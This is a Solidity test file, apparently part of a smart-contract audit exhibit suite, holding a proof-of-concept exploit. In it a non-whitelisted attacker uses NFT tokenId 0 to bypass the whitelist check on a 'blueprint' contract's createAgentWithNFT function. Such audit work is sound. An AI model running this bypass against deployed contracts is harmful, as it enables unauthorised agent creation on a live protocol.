// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        MockERC721 nft = new MockERC721();

        // Normal protocol configuration: set the NFT contract and mint tokenId 0 to the attacker.
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 0);

        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "base64Proposal";
        string memory serverURL = "app.crestal.network";

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should not be whitelisted");

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            proposal,
            address(0),
            serverURL,
            uint256(0)
        );

        vm.startPrank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgentWithNFTTokenZero", address(blueprint), data);
        vm.stopPrank();

        assertTrue(ok, "bypass failed");
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "agent not created");
        assertEq(uint256(blueprint.nftTokenIdMap(0)), 2, "tokenId 0 not marked as used");
    }
}
